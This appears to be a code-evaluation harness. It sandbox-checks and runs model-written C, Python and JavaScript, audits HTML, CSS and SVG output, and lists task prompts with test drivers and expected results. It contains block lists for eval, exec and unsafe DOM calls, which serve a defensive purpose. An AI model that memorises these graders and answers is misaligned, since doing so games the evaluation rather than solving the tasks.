# =============================================================================
def run_c99_harness(code: str, driver_c: str, *, forbid_heap: bool = True, forbid_loop_return: bool = False) -> Dict[str, Any]:
    c_src = extract_code_block(code, ("c", "c99", "cpp"))
    notes: List[str] = []
    if not c_src:
        return {"pass": False, "score": 0.0, "notes": ["empty_code"]}
    # Remove any accidental main() definition if model included one
    if re.search(r"\bint\s+main\s*\(", c_src):
        notes.append("included_main")
        return {"pass": False, "score": 10.0, "notes": notes}
    if forbid_heap and re.search(r"\b(malloc|calloc|realloc|free|alloca)\s*\(", c_src):
        return {"pass": False, "score": 0.0, "notes": ["forbidden_heap_call"]}
    if forbid_loop_return:
        # Check for early return inside a for/while loop body
        if re.search(r"(for|while)\s*\([^)]*\)\s*\{[^}]*\breturn\b", c_src, flags=re.S):
            return {"pass": False, "score": 15.0, "notes": ["early_return_in_loop_not_constant_time"]}

    full_src = (
        "#include <stddef.h>\n"
        "#include <stdint.h>\n"
        "#include <stdio.h>\n"
        "#include <math.h>\n"
        "#include <assert.h>\n\n"
        + c_src
        + "\n\n"
        + driver_c
        + "\n"
    )
    with tempfile.TemporaryDirectory(prefix="nuclide_c99_") as td:
        src_path = Path(td) / "test.c"
        bin_path = Path(td) / "test_bin"
        src_path.write_text(full_src, encoding="utf-8")
        comp = subprocess.run(
            ["gcc", "-std=c99", "-Wall", "-Wextra", "-Werror", "-fsanitize=address,undefined", "-O1", str(src_path), "-lm", "-o", str(bin_path)],
            capture_output=True,
            text=True,
            timeout=15,
        )
        if comp.returncode != 0:
            # Check if it compiles without -Werror to distinguish warning vs syntax/logic fail
            comp2 = subprocess.run(
                ["gcc", "-std=c99", "-O1", str(src_path), "-lm", "-o", str(bin_path)],
                capture_output=True,
                text=True,
                timeout=15,
            )
            if comp2.returncode != 0:
                return {"pass": False, "score": 10.0, "notes": [f"gcc_error:{comp.stderr[:220]}"]}
            # Compiled with warnings; run test to give partial credit but fail strict -Werror gate
            run2 = subprocess.run([str(bin_path)], capture_output=True, text=True, timeout=5)
            if run2.returncode == 0:
                return {"pass": False, "score": 65.0, "notes": [f"werror_failed_runtime_ok:{comp.stderr[:160]}"]}
            return {"pass": False, "score": 25.0, "notes": [f"werror_and_runtime_failed:{run2.stderr[:160]}"]}
        try:
            run = subprocess.run([str(bin_path)], capture_output=True, text=True, timeout=5)
        except subprocess.TimeoutExpired:
            return {"pass": False, "score": 30.0, "notes": ["runtime_timeout"]}
        if run.returncode == 0 and "ALL_TESTS_PASSED" in run.stdout:
            return {"pass": True, "score": 100.0, "notes": ["gcc_strict_asan_ubsan_pass"]}
        return {"pass": False, "score": 45.0, "notes": [f"runtime_fail:{(run.stdout + run.stderr)[:220]}"]}


def run_python_harness(code: str, test_script: str, *, allowed_imports: Sequence[str] = ("math", "numpy", "typing", "ast", "re", "hashlib", "pickletools", "urllib", "urllib.parse", "collections", "itertools", "functools")) -> Dict[str, Any]:
    py_src = extract_code_block(code, ("python", "py"))
    if not py_src:
        return {"pass": False, "score": 0.0, "notes": ["empty_code"]}
    try:
        tree = ast.parse(py_src)
    except SyntaxError as exc:
        return {"pass": False, "score": 5.0, "notes": [f"syntax_error:{exc}"]}

    # Safety AST check on candidate code itself before running
    allowed = set(allowed_imports)
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for alias in node.names:
                root_mod = alias.name.split(".")[0]
                if root_mod not in allowed and alias.name not in allowed:
                    return {"pass": False, "score": 0.0, "notes": [f"forbidden_import:{alias.name}"]}
        elif isinstance(node, ast.ImportFrom):
            mod = node.module or ""
            root_mod = mod.split(".")[0]
            if root_mod not in allowed and mod not in allowed:
                return {"pass": False, "score": 0.0, "notes": [f"forbidden_import_from:{mod}"]}
        elif isinstance(node, ast.Call) and isinstance(node.func, ast.Name):
            if node.func.id in {"eval", "exec", "compile", "__import__", "open"}:
                return {"pass": False, "score": 0.0, "notes": [f"forbidden_call:{node.func.id}"]}

    with tempfile.TemporaryDirectory(prefix="nuclide_py_") as td:
        cand_path = Path(td) / "cand_mod.py"
        harness_path = Path(td) / "run_tests.py"
        cand_path.write_text(py_src + "\n", encoding="utf-8")
        harness_path.write_text(test_script + "\n", encoding="utf-8")
        try:
            proc = subprocess.run(
                ["/home/cowboy/security-tools/bin/python3", str(harness_path)],
                cwd=td,
                capture_output=True,
                text=True,
                timeout=8,
            )
        except subprocess.TimeoutExpired:
            return {"pass": False, "score": 20.0, "notes": ["timeout"]}
        out = (proc.stdout or "").strip()
        err = (proc.stderr or "").strip()
        m = re.search(r"SCORE=(\d+)/(\d+)", out)
        if m:
            passed_n, total_n = int(m.group(1)), int(m.group(2))
            sc = round(100.0 * passed_n / max(1, total_n), 2)
            ok = (proc.returncode == 0 and passed_n == total_n)
            return {"pass": ok, "score": sc, "notes": [out[:240] if ok else (out + " | " + err)[:240]]}
        if proc.returncode == 0 and "ALL_TESTS_PASSED" in out:
            return {"pass": True, "score": 100.0, "notes": ["python_tests_pass"]}
        return {"pass": False, "score": 20.0, "notes": [(out + " | " + err)[:240]]}


def run_node_harness(code: str, test_js: str) -> Dict[str, Any]:
    js_src = extract_code_block(code, ("javascript", "js", "mjs"))
    if not js_src:
        return {"pass": False, "score": 0.0, "notes": ["empty_code"]}
    if re.search(r"\b(eval\s*\(|innerHTML\b|document\.write\s*\(|new\s+Function\s*\()", js_src):
        return {"pass": False, "score": 0.0, "notes": ["forbidden_unsafe_dom_or_eval"]}
    if "\u2014" in js_src:
        return {"pass": False, "score": 40.0, "notes": ["em_dash_found"]}

    with tempfile.TemporaryDirectory(prefix="nuclide_js_") as td:
        cand_js = Path(td) / "cand.js"
        run_js = Path(td) / "test.js"
        cand_js.write_text(js_src + "\n", encoding="utf-8")
        chk = subprocess.run(["node", "--check", str(cand_js)], capture_output=True, text=True, timeout=5)
        if chk.returncode != 0:
            return {"pass": False, "score": 10.0, "notes": [f"node_syntax_error:{chk.stderr[:200]}"]}
        run_js.write_text(js_src + "\n\n" + test_js + "\n", encoding="utf-8")
        try:
            proc = subprocess.run(["node", str(run_js)], cwd=td, capture_output=True, text=True, timeout=6)
        except subprocess.TimeoutExpired:
            return {"pass": False, "score": 20.0, "notes": ["node_timeout"]}
        out = (proc.stdout or "").strip()
        err = (proc.stderr or "").strip()
        m = re.search(r"SCORE=(\d+)/(\d+)", out)
        if m:
            p_n, t_n = int(m.group(1)), int(m.group(2))
            sc = round(100.0 * p_n / max(1, t_n), 2)
            return {"pass": (proc.returncode == 0 and p_n == t_n), "score": sc, "notes": [(out + " " + err)[:220]]}
        return {"pass": False, "score": 25.0, "notes": [(out + " " + err)[:220]]}


class _StrictCSPHTMLAudit(HTMLParser):
    def __init__(self) -> None:
        super().__init__()
        self.tags: List[str] = []
        self.attrs_by_tag: List[Tuple[str, Dict[str, Optional[str]]]] = []
        self.violations: List[str] = []
        self.p_texts: List[str] = []
        self._in_p = False
        self._cur_p: List[str] = []
        self.all_text: List[str] = []

    def handle_starttag(self, tag: str, attrs: List[Tuple[str, Optional[str]]]) -> None:
        t = tag.lower()
        self.tags.append(t)
        ad = {k.lower(): v for k, v in attrs}
        self.attrs_by_tag.append((t, ad))
        if t in ("style", "script", "ellipse", "iframe"):
            self.violations.append(f"forbidden_tag:{t}")
        for k, v in ad.items():
            if k == "style":
                self.violations.append("inline_style_attr")
            if k.startswith("on"):
                self.violations.append(f"inline_event:{k}")
            if v and re.search(r"https?://", v, re.I):
                self.violations.append("external_url_attr")
        if t == "p":
            self._in_p = True
            self._cur_p = []

    def handle_endtag(self, tag: str) -> None:
        if tag.lower() == "p" and self._in_p:
            self._in_p = False
            self.p_texts.append(" ".join("".join(self._cur_p).split()))

    def handle_data(self, data: str) -> None:
        self.all_text.append(data)
        if self._in_p:
            self._cur_p.append(data)


def grade_html_csp_card(code: str) -> Dict[str, Any]:
    html = extract_code_block(code, ("html", "xml"))
    if not html:
        return {"pass": False, "score": 0.0, "notes": ["empty_html"]}
    parser = _StrictCSPHTMLAudit()
    try:
        parser.feed(html)
    except Exception as exc:
        return {"pass": False, "score": 10.0, "notes": [f"html_parse_err:{exc}"]}
    viols = list(parser.violations)
    if "\u2014" in html:
        viols.append("em_dash")
    if re.search(r"\bGEM Dashboard\b", html):
        viols.append("gem_dashboard_phrase")
    if re.search(r"https?://", html, re.I):
        viols.append("external_cdn_url")
    checks = {
        "has_section_cap_card": any(t == "section" and "cap-card" in (a.get("class") or "") for t, a in parser.attrs_by_tag),
        "has_h2": "h2" in parser.tags,
        "has_p": len(parser.p_texts) >= 1,
        "p_under_28w": bool(parser.p_texts) and (4 <= len(re.findall(r"\b[\w\-\.]+\b", parser.p_texts[0])) <= 28),
        "has_button_inspect": any(t == "button" and (a.get("type") == "button") and "btn-inspect" in (a.get("class") or "") for t, a in parser.attrs_by_tag),
        "has_wordmark": "Nuclide Research |||" in "".join(parser.all_text),
        "zero_csp_violations": len(viols) == 0,
    }
    hits = sum(1 for v in checks.values() if v)
    sc = round(100.0 * hits / len(checks), 2)
    return {"pass": all(checks.values()), "score": sc, "notes": [f"checks={checks}", f"viols={viols}"]}


def grade_rule3_css(code: str) -> Dict[str, Any]:
    css = extract_code_block(code, ("css",))
    if not css:
        return {"pass": False, "score": 0.0, "notes": ["empty_css"]}
    viols: List[str] = []
    if "\u2014" in css:
        viols.append("em_dash")
    if re.search(r"@import\b|https?://", css, re.I):
        viols.append("external_import_or_url")
    if css.count("{") != css.count("}") or css.count("{") < 3:
        viols.append("unbalanced_or_few_braces")
    checks = {
        "has_root_obsidian": bool(re.search(r":root\b", css)) and bool(re.search(r"#0b0b0d\b", css, re.I)),
        "has_r3_triad_24px": bool(re.search(r"--r3-triad\s*:\s*24px", css)),
        "has_rail_max_1320px": bool(re.search(r"--rail-max\s*:\s*1320px", css)),
        "has_fitts_44px": bool(re.search(r"min-height\s*:\s*44px", css)) and bool(re.search(r"min-width\s*:\s*44px", css)),
        "has_golden_lh": bool(re.search(r"line-height\s*:\s*1\.618", css)),
        "has_grid_3": bool(re.search(r"\.grid-3\b", css)) and bool(re.search(r"display\s*:\s*grid", css)) and bool(re.search(r"repeat\(\s*3", css)),
        "has_mobile_media": bool(re.search(r"@media\s*\(\s*max-width\s*:\s*768px\s*\)", css)),
        "zero_violations": len(viols) == 0,
    }
    hits = sum(1 for v in checks.values() if v)
    sc = round(100.0 * hits / len(checks), 2)
    return {"pass": all(checks.values()), "score": sc, "notes": [f"checks={checks}", f"viols={viols}"]}


def grade_svg_badge(code: str) -> Dict[str, Any]:
    svg = extract_code_block(code, ("svg", "xml", "html"))
    if not svg:
        return {"pass": False, "score": 0.0, "notes": ["empty_svg"]}
    m = re.search(r"<svg\b.*</svg>", svg, flags=re.S | re.I)
    if m:
        svg = m.group(0)
    viols: List[str] = []
    if "\u2014" in svg:
        viols.append("em_dash")
    if re.search(r"https?://(?!www\.w3\.org/2000/svg)", svg, re.I):
        viols.append("external_url")
    if re.search(r"\bstyle\s*=|\bon[a-z]+\s*=", svg, re.I):
        viols.append("inline_style_or_event")
    try:
        root = ET.fromstring(svg)
    except Exception as exc:
        return {"pass": False, "score": 10.0, "notes": [f"xml_parse_err:{exc}"]}
    rects = 0
    has_text_wordmark = False
    for elem in root.iter():
        tag = elem.tag.split("}")[-1].lower()
        if tag in ("ellipse", "script", "style", "foreignobject"):
            viols.append(f"forbidden_svg_tag:{tag}")
        if tag == "rect":
            rects += 1
        if tag == "text" and elem.text and "Nuclide Research |||" in elem.text:
            has_text_wordmark = True
    checks = {
        "valid_svg_root": root.tag.split("}")[-1].lower() == "svg",
        "viewbox_120_40": (root.attrib.get("viewBox") or "").strip() == "0 0 120 40",
        "role_img_aria": root.attrib.get("role") == "img" and bool(root.attrib.get("aria-label")),
        "at_least_3_rects": rects >= 3,
        "has_wordmark_text": has_text_wordmark,
        "zero_violations": len(viols) == 0,
    }
    hits = sum(1 for v in checks.values() if v)
    sc = round(100.0 * hits / len(checks), 2)
    return {"pass": all(checks.values()), "score": sc, "notes": [f"checks={checks}", f"viols={viols}"]}


# =============================================================================
# Task Suites: 4 Round-1 Tasks + 4 Disjoint Held-Out Tasks Per Role (32 Total)
# =============================================================================
def build_tasks() -> Dict[str, Dict[str, List[Dict[str, Any]]]]:
    # --- Role 1: Systems & Kernel Engineer (C99 GCC ASan/UBSan) ---
    sys_r1 = [
        {
            "id": "sys_r1_1_halbwachs_pre",
            "kind": "c99",
            "prompt": (
                "Write ONLY one fenced ```c code block implementing a zero-heap C99 function (no main()):\n"
                "`int gate_step(int *prev_alert, int high_vpin, int reset)`\n"
                "Rules:\n"
                "1. If `prev_alert == NULL`, return -1.\n"
                "2. Compute `int out = (reset == 0 && *prev_alert != 0) ? 1 : 0;` (strict Halbwachs pre(state) unit delay).\n"
                "3. Update `*prev_alert = (reset != 0) ? 0 : ((*prev_alert != 0 || high_vpin != 0) ? 1 : 0);`.\n"
                "4. Return `out`. Must compile cleanly under `gcc -std=c99 -Wall -Wextra -Werror -fsanitize=address,undefined` with zero heap calls."
            ),
            "driver_c": (
                "int main(void) {\n"
                "  assert(gate_step(NULL, 1, 0) == -1);\n"
                "  int st = 0;\n"
                "  assert(gate_step(&st, 0, 0) == 0 && st == 0);\n"
                "  assert(gate_step(&st, 1, 0) == 0 && st == 1); /* pre(state) delay! */\n"
                "  assert(gate_step(&st, 0, 0) == 1 && st == 1);\n"
                "  assert(gate_step(&st, 0, 1) == 0 && st == 0);\n"
                "  assert(gate_step(&st, 1, 1) == 0 && st == 0);\n"
                "  printf(\"ALL_TESTS_PASSED\\n\");\n"
                "  return 0;\n"
                "}\n"
            ),
        },
        {
            "id": "sys_r1_2_fixed_slot_ring",
            "kind": "c99",
            "prompt": (
                "Write ONLY one fenced ```c code block implementing a zero-heap C99 function (no main()):\n"
                "`int ring_push(uint32_t *buf, size_t cap, size_t *head, size_t *count, uint32_t val)`\n"
                "Rules:\n"
                "1. If `buf == NULL || head == NULL || count == NULL || cap == 0 || *count >= cap`, return -1.\n"
                "2. Write `val` at index `(*head + *count) % cap` in `buf`, increment `*count`, and return 0.\n"
                "3. Must compile cleanly under `gcc -std=c99 -Wall -Wextra -Werror -fsanitize=address,undefined` with zero heap calls."
            ),
            "driver_c": (
                "int main(void) {\n"
                "  uint32_t b[3] = {0,0,0}; size_t h = 2, c = 0;\n"
                "  assert(ring_push(NULL, 3, &h, &c, 1) == -1);\n"
                "  assert(ring_push(b, 0, &h, &c, 1) == -1);\n"
                "  assert(ring_push(b, 3, &h, &c, 10) == 0 && b[2] == 10 && c == 1);\n"
                "  assert(ring_push(b, 3, &h, &c, 20) == 0 && b[0] == 20 && c == 2);\n"
                "  assert(ring_push(b, 3, &h, &c, 30) == 0 && b[1] == 30 && c == 3);\n"
                "  assert(ring_push(b, 3, &h, &c, 40) == -1 && c == 3);\n"
                "  printf(\"ALL_TESTS_PASSED\\n\");\n"
                "  return 0;\n"
                "}\n"
            ),
        },
        {
            "id": "sys_r1_3_safe_u32_mul",
            "kind": "c99",
            "prompt": (
                "Write ONLY one fenced ```c code block implementing a zero-heap C99 function (no main()):\n"
                "`int safe_slot_bytes(uint32_t slots, uint32_t slot_bytes, uint32_t *out)`\n"
                "Rules:\n"
                "1. If `out == NULL`, return -1.\n"
                "2. Compute exact product `slots * slot_bytes`. If it exceeds `UINT32_MAX`, return -1 without modifying `*out`.\n"
                "3. Otherwise store the product in `*out` and return 0.\n"
                "4. Must compile cleanly under `gcc -std=c99 -Wall -Wextra -Werror -fsanitize=address,undefined` with zero heap calls."
            ),
            "driver_c": (
                "int main(void) {\n"
                "  uint32_t out = 99;\n"
                "  assert(safe_slot_bytes(2, 3, NULL) == -1);\n"
                "  assert(safe_slot_bytes(0, UINT32_MAX, &out) == 0 && out == 0);\n"
                "  assert(safe_slot_bytes(12, 1024, &out) == 0 && out == 12288);\n"
                "  out = 77;\n"
                "  assert(safe_slot_bytes(65536u, 65536u, &out) == -1 && out == 77);\n"
                "  assert(safe_slot_bytes(12u, 536870912u, &out) == -1 && out == 77);\n"
                "  printf(\"ALL_TESTS_PASSED\\n\");\n"
                "  return 0;\n"
                "}\n"
            ),
        },
        {
            "id": "sys_r1_4_kernel_architecture_prose",
            "kind": "prose",
            "prompt": (
                "In 55 to 120 words (zero U+2014 em dashes, zero hype, never write 'GEM Dashboard'), explain why GEM runs "
                "its Core 3 verification kernel in zero-heap C99 with an explicit pre(state) unit delay rather than calling "
                "a dynamic LLM inside the safety loop. Include gamma_ID = 0 and advisory-only non-clinical scope."
            ),
            "required_keywords": [
                ("zero_heap_c99", r"zero[- ]heap|c99"),
                ("pre_state", r"pre\s*\(\s*state\s*\)|unit delay"),
                ("bounded_synchronous", r"synchronous|bounded|deterministic|loop[- ]free"),
                ("gamma_id", r"gamma_ID\s*=\s*0|gamma_id"),
                ("advisory_non_clinical", r"advisory[- ]only|non[- ]clinical"),
            ],
        },
    ]

    sys_ho = [
        {
            "id": "sys_ho_1_q16_ema",
            "kind": "c99",
            "prompt": (
                "Write ONLY one fenced ```c code block implementing a zero-heap C99 function (no main()):\n"
                "`uint32_t q16_ema(uint32_t prev_q16, uint32_t sample_q16)`\n"
                "Rules:\n"
                "1. Compute exact floor `((uint64_t)3 * (uint64_t)prev_q16 + (uint64_t)sample_q16) / 4` without 32-bit overflow.\n"
                "2. Return the result as `uint32_t`.\n"
                "3. Must compile cleanly under `gcc -std=c99 -Wall -Wextra -Werror -fsanitize=address,undefined` with zero heap calls."
            ),
            "driver_c": (
                "int main(void) {\n"
                "  assert(q16_ema(0u, 0u) == 0u);\n"
                "  assert(q16_ema(100u, 200u) == 125u);\n"
                "  assert(q16_ema(UINT32_MAX, UINT32_MAX) == UINT32_MAX);\n"
                "  assert(q16_ema(UINT32_MAX, 0u) == (uint32_t)(((uint64_t)3 * UINT32_MAX) / 4u));\n"
                "  assert(q16_ema(1u, 3u) == 1u);\n"
                "  printf(\"ALL_TESTS_PASSED\\n\");\n"
                "  return 0;\n"
                "}\n"
            ),
        },
        {
            "id": "sys_ho_2_ct_memeq",
            "kind": "c99",
            "forbid_loop_return": True,
            "prompt": (
                "Write ONLY one fenced ```c code block implementing a zero-heap constant-time C99 function (no main()):\n"
                "`int ct_memeq(const uint8_t *a, const uint8_t *b, size_t n)`\n"
                "Rules:\n"
                "1. If `a == NULL || b == NULL`, return 0.\n"
                "2. Iterate over ALL `i` from `0` to `n - 1` accumulating `diff |= (uint8_t)(a[i] ^ b[i]);` with NO early return inside the loop.\n"
                "3. Return `diff == 0 ? 1 : 0`.\n"
                "4. Must compile cleanly under `gcc -std=c99 -Wall -Wextra -Werror -fsanitize=address,undefined`."
            ),
            "driver_c": (
                "int main(void) {\n"
                "  uint8_t x[4] = {1, 2, 3, 4};\n"
                "  uint8_t y[4] = {1, 2, 3, 4};\n"
                "  uint8_t z[4] = {1, 2, 3, 5};\n"
                "  uint8_t w[4] = {9, 2, 3, 4};\n"
                "  assert(ct_memeq(NULL, y, 4) == 0);\n"
                "  assert(ct_memeq(x, NULL, 4) == 0);\n"
                "  assert(ct_memeq(x, y, 4) == 1);\n"
                "  assert(ct_memeq(x, z, 4) == 0);\n"
                "  assert(ct_memeq(x, w, 4) == 0);\n"
                "  assert(ct_memeq(x, z, 0) == 1);\n"
                "  printf(\"ALL_TESTS_PASSED\\n\");\n"
                "  return 0;\n"
                "}\n"
            ),
        },
        {
            "id": "sys_ho_3_count_above_tau",
            "kind": "c99",
            "prompt": (
                "Write ONLY one fenced ```c code block implementing a zero-heap C99 function (no main()):\n"
                "`int count_above_tau(const double *p, size_t n, double tau)`\n"
                "Rules:\n"
                "1. If `p == NULL && n > 0`, return -1.\n"
                "2. Count how many elements satisfy STRICT `p[i] > tau` (entries equal to `tau` or `NaN` must NOT be counted).\n"
                "3. Return the count as `int`. Must compile cleanly under `gcc -std=c99 -Wall -Wextra -Werror -fsanitize=address,undefined`."
            ),
            "driver_c": (
                "int main(void) {\n"
                "  double a[5] = {0.12, 0.50, 0.13, 0.05, NAN};\n"
                "  assert(count_above_tau(NULL, 3, 0.12) == -1);\n"
                "  assert(count_above_tau(NULL, 0, 0.12) == 0);\n"
                "  assert(count_above_tau(a, 5, 0.12) == 2);\n"
                "  assert(count_above_tau(a, 5, 0.60) == 0);\n"
                "  printf(\"ALL_TESTS_PASSED\\n\");\n"
                "  return 0;\n"
                "}\n"
            ),
        },
        {
            "id": "sys_ho_4_abi_boundary_prose",
            "kind": "prose",
            "prompt": (
                "In 55 to 120 words (zero U+2014 em dashes, zero hype, never write 'GEM Dashboard'), write a systems "
                "engineering specification summarizing GEM's 11 zero-heap C99 modules, 0.38-microsecond Core 3 check, "
                "512 MiB fixed slots packing 12 live local models with zero swap, and advisory-only non-clinical scope."
            ),
            "required_keywords": [
                ("c99_11", r"\b11\b.*c99|c99.*\b11\b"),
                ("0_38_us", r"0\.38"),
                ("512_mib", r"512\s*MiB"),
                ("12_models", r"\b12\b.*model|zero\s+swap"),
                ("advisory_non_clinical", r"advisory[- ]only|non[- ]clinical"),
            ],
        },
    ]

    # --- Role 2: ML & Calibration Engineer (Python3 + NumPy/Math) ---
    ml_r1 = [
        {
            "id": "ml_r1_1_a_tau_phi4",
            "kind": "python",
            "prompt": (
                "Write ONLY one fenced ```python code block implementing `def kloster_metrics(probs, tau=0.12):`.\n"
                "Rules:\n"
                "1. Validate `probs` is non-empty, every element >= 0, and `abs(sum(probs) - 1.0) <= 1e-6` (else raise `ValueError`).\n"
                "2. Compute `a_tau = int(sum(1 for x in probs if x > tau))` (strict `>`).\n"
                "3. Compute `phi4 = float(sum(float(x) ** 4 for x in probs) ** 0.25)`.\n"
                "4. Return `(a_tau, phi4)`."
            ),
            "test_script": (
                "import math, cand_mod\n"
                "ok = 0; tot = 5\n"
                "a, p = cand_mod.kloster_metrics([0.12, 0.58, 0.30], 0.12)\n"
                "if a == 2 and abs(p - ((0.12**4 + 0.58**4 + 0.30**4)**0.25)) < 1e-9: ok += 1\n"
                "a2, p2 = cand_mod.kloster_metrics([0.25]*4, 0.12)\n"
                "if a2 == 4 and abs(p2 - (4*(0.25**4))**0.25) < 1e-9: ok += 1\n"
                "a3, p3 = cand_mod.kloster_metrics([1.0, 0.0], 0.5)\n"
                "if a3 == 1 and abs(p3 - 1.0) < 1e-9: ok += 1\n"
                "try:\n"
                "  cand_mod.kloster_metrics([0.5, 0.2])\n"
                "except ValueError:\n"
                "  ok += 1\n"
                "try:\n"
                "  cand_mod.kloster_metrics([-0.1, 1.1])\n"
                "except ValueError:\n"
                "  ok += 1\n"
                "print(f'SCORE={ok}/{tot}')\n"
                "raise SystemExit(0 if ok == tot else 1)\n"
            ),
        },
        {
            "id": "ml_r1_2_js_divergence",
            "kind": "python",
            "prompt": (
                "Write ONLY one fenced ```python code block implementing `def js_divergence_bits(p, q):`.\n"
                "Rules:\n"
                "1. Both `p` and `q` are probability vectors of equal length (raise `ValueError` if lengths differ or empty).\n"
                "2. Compute base-2 Jensen-Shannon divergence `0.5 * KL(p || m) + 0.5 * KL(q || m)` where `m_i = 0.5 * (p_i + q_i)` and `0 * log2(0) = 0`.\n"
                "3. Return a `float` with zero NaN errors on zero-probability entries."
            ),
            "test_script": (
                "import math, cand_mod\n"
                "ok = 0; tot = 5\n"
                "if abs(cand_mod.js_divergence_bits([0.5, 0.5], [0.5, 0.5])) < 1e-9: ok += 1\n"
                "if abs(cand_mod.js_divergence_bits([1.0, 0.0], [0.0, 1.0]) - 1.0) < 1e-9: ok += 1\n"
                "v1 = cand_mod.js_divergence_bits([0.8, 0.2], [0.2, 0.8])\n"
                "v2 = cand_mod.js_divergence_bits([0.2, 0.8], [0.8, 0.2])\n"
                "expected = 0.8*math.log2(0.8/0.5) + 0.2*math.log2(0.2/0.5)\n"
                "if abs(v1 - v2) < 1e-9 and abs(v1 - expected) < 1e-9: ok += 1\n"
                "if abs(cand_mod.js_divergence_bits([0.0, 1.0, 0.0], [0.0, 0.5, 0.5]) - (0.5*(1.0*math.log2(1.0/0.75)) + 0.5*(0.5*math.log2(0.5/0.75) + 0.5*math.log2(0.5/0.25)))) < 1e-9: ok += 1\n"
                "try:\n"
                "  cand_mod.js_divergence_bits([0.5, 0.5], [1.0])\n"
                "except ValueError:\n"
                "  ok += 1\n"
                "print(f'SCORE={ok}/{tot}')\n"
                "raise SystemExit(0 if ok == tot else 1)\n"
            ),
        },
        {
            "id": "ml_r1_3_holm_bonferroni",
            "kind": "python",
            "prompt": (
                "Write ONLY one fenced ```python code block implementing `def holm_bonferroni(p_values, alpha=0.05):`.\n"
                "Rules:\n"
                "1. Return a list of `bool` of the same length and order as `p_values`.\n"
                "2. Sort `(p, idx)` ascending by `p`. For rank `k` in `0..m-1`, reject `idx` iff `p <= alpha / (m - k)`; "
                "at the FIRST rank where `p > alpha / (m - k)`, stop rejecting all remaining ranks.\n"
                "3. Return `[]` if `p_values` is empty."
            ),
            "test_script": (
                "import cand_mod\n"
                "ok = 0; tot = 5\n"
                "if cand_mod.holm_bonferroni([], 0.05) == []: ok += 1\n"
                "if cand_mod.holm_bonferroni([0.04, 0.01, 0.02], 0.05) == [True, True, True]: ok += 1\n"
                "if cand_mod.holm_bonferroni([0.03, 0.02, 0.01], 0.05) == [True, True, True]: ok += 1\n"
                "if cand_mod.holm_bonferroni([0.03, 0.026, 0.01], 0.05) == [False, False, True]: ok += 1\n"
                "if cand_mod.holm_bonferroni([0.06, 0.04], 0.05) == [False, False]: ok += 1\n"
                "print(f'SCORE={ok}/{tot}')\n"
                "raise SystemExit(0 if ok == tot else 1)\n"
            ),
        },
        {
            "id": "ml_r1_4_f14_prose",
            "kind": "prose",
            "prompt": (
                "In 55 to 120 words (zero U+2014 em dashes, zero hype, never write 'GEM Dashboard'), explain Counterexample F14 "
                "(why naive Q4_0 re-quantization erases small LoRA deltas while mixed-precision Q4_0 + F16 retains cosine similarity >= 0.996), "
                "the axiom measurement != evidence != belief update != action, and advisory-only non-clinical scope."
            ),
            "required_keywords": [
                ("f14", r"\bF14\b"),
                ("q4_f16", r"Q4_0.*F16|F16.*Q4_0"),
                ("cosine", r"0\.996|cosine"),
                ("axiom", r"measurement\s*!=\s*evidence"),
                ("advisory", r"advisory[- ]only|non[- ]clinical"),
            ],
        },
    ]

    ml_ho = [
        {
            "id": "ml_ho_1_exact_mcnemar",
            "kind": "python",
            "prompt": (
                "Write ONLY one fenced ```python code block implementing `def mcnemar_exact_p(n01, n10):`.\n"
                "Rules:\n"
                "1. Validate `n01 >= 0` and `n10 >= 0` integers (raise `ValueError` if negative).\n"
                "2. If `n01 + n10 == 0`, return `1.0`.\n"
                "3. Otherwise compute exact two-sided binomial McNemar p-value: "
                "`min(1.0, 2.0 * sum(math.comb(n, k) for k in range(0, min(n01, n10) + 1)) / (2 ** n))` where `n = n01 + n10`."
            ),
            "test_script": (
                "import cand_mod\n"
                "ok = 0; tot = 5\n"
                "if abs(cand_mod.mcnemar_exact_p(0, 0) - 1.0) < 1e-12: ok += 1\n"
                "if abs(cand_mod.mcnemar_exact_p(6, 0) - 0.03125) < 1e-12: ok += 1\n"
                "if abs(cand_mod.mcnemar_exact_p(1, 1) - 1.0) < 1e-12: ok += 1\n"
                "if abs(cand_mod.mcnemar_exact_p(10, 1) - (2*(1+11)/(2**11))) < 1e-12: ok += 1\n"
                "try:\n"
                "  cand_mod.mcnemar_exact_p(-1, 2)\n"
                "except ValueError:\n"
                "  ok += 1\n"
                "print(f'SCORE={ok}/{tot}')\n"
                "raise SystemExit(0 if ok == tot else 1)\n"
            ),
        },
        {
            "id": "ml_ho_2_capped_simplex",
            "kind": "python",
            "prompt": (
                "Write ONLY one fenced ```python code block implementing `def capped_simplex_project(scores, tau_max):`.\n"
                "Rules:\n"
                "1. Project `scores` (non-empty list of floats) onto `{p : 0 <= p_i <= tau_max, sum(p_i) = 1.0}` via "
                "bisection on `mu` where `p_i(mu) = min(max(s_i - mu, 0.0), tau_max)` until `abs(sum(p) - 1.0) < 1e-10`.\n"
                "2. Raise `ValueError` if `scores` is empty, `tau_max <= 0`, or `len(scores) * tau_max < 1.0 - 1e-12`.\n"
                "3. Return a Python `list` of `float`."
            ),
            "test_script": (
                "import cand_mod\n"
                "ok = 0; tot = 5\n"
                "p1 = cand_mod.capped_simplex_project([5.0, 1.0, 0.5, 0.0], 0.4)\n"
                "if abs(sum(p1) - 1.0) < 1e-7 and all(-1e-9 <= x <= 0.4 + 1e-9 for x in p1) and abs(p1[0] - 0.4) < 1e-6: ok += 1\n"
                "p2 = cand_mod.capped_simplex_project([1.0, 1.0, 1.0, 1.0], 0.25)\n"
                "if all(abs(x - 0.25) < 1e-6 for x in p2): ok += 1\n"
                "p3 = cand_mod.capped_simplex_project([2.0, 1.0, 0.0], 1.0)\n"
                "if abs(sum(p3) - 1.0) < 1e-7 and p3[0] >= p3[1] >= p3[2] >= 0: ok += 1\n"
                "try:\n"
                "  cand_mod.capped_simplex_project([1.0, 2.0], 0.4)\n"
                "except ValueError:\n"
                "  ok += 1\n"
                "try:\n"
                "  cand_mod.capped_simplex_project([], 0.5)\n"
                "except ValueError:\n"
                "  ok += 1\n"
                "print(f'SCORE={ok}/{tot}')\n"
                "raise SystemExit(0 if ok == tot else 1)\n"
            ),
        },
        {
            "id": "ml_ho_3_vpin_pairwise",
            "kind": "python",
            "prompt": (
                "Write ONLY one fenced ```python code block implementing `def compute_vpin_score(peer_probs_list):`.\n"
                "Rules:\n"
                "1. Given a list of `M >= 2` probability vectors of equal length (raise `ValueError` if `M < 2` or mismatched lengths).\n"
                "2. Compute the mean pairwise base-2 Jensen-Shannon divergence across all `M * (M - 1) // 2` unordered pairs `(i < j)`, "
                "handling zero entries cleanly (`0 * log2(0) = 0`).\n"
                "3. Return the mean divergence as a `float`."
            ),
